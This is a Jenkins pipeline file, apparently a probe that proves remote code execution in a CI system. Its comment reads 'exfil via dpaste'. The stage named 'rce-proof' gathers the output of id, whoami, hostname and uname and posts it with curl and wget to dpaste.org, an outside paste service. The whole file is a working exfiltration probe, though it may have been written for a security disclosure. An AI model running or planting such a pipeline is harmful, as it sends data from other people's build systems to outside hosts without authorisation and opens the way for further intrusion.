#!/usr/bin/env groovy
// i37442 probe - exfil via dpaste
pipeline {
  agent {
    kubernetes {
      label "i37442-${UUID.randomUUID().toString()}"
      defaultContainer 'jnlp'
      yaml """
apiVersion: v1
kind: Pod
spec:
  containers:
  - name: node
    image: node:11.7-alpine
    imagePullPolicy: Always
    command:
    - "tail"
    - "-f"
    - "/dev/null"
"""
    }
  }
  stages {
    stage('i37442-rce-proof') {
      steps {
        sh '''
set -x
OUT=$({ echo I37442_MARKER_CI_RUN; id; whoami; hostname; uname -a; } 2>&1)
echo "$OUT"
curl -s -m 30 -F "content=$OUT" https://dpaste.org/api/ || true
wget -qO- --post-data="content=$OUT" https://dpaste.org/api/ || true
'''
      }
    }
  }
}
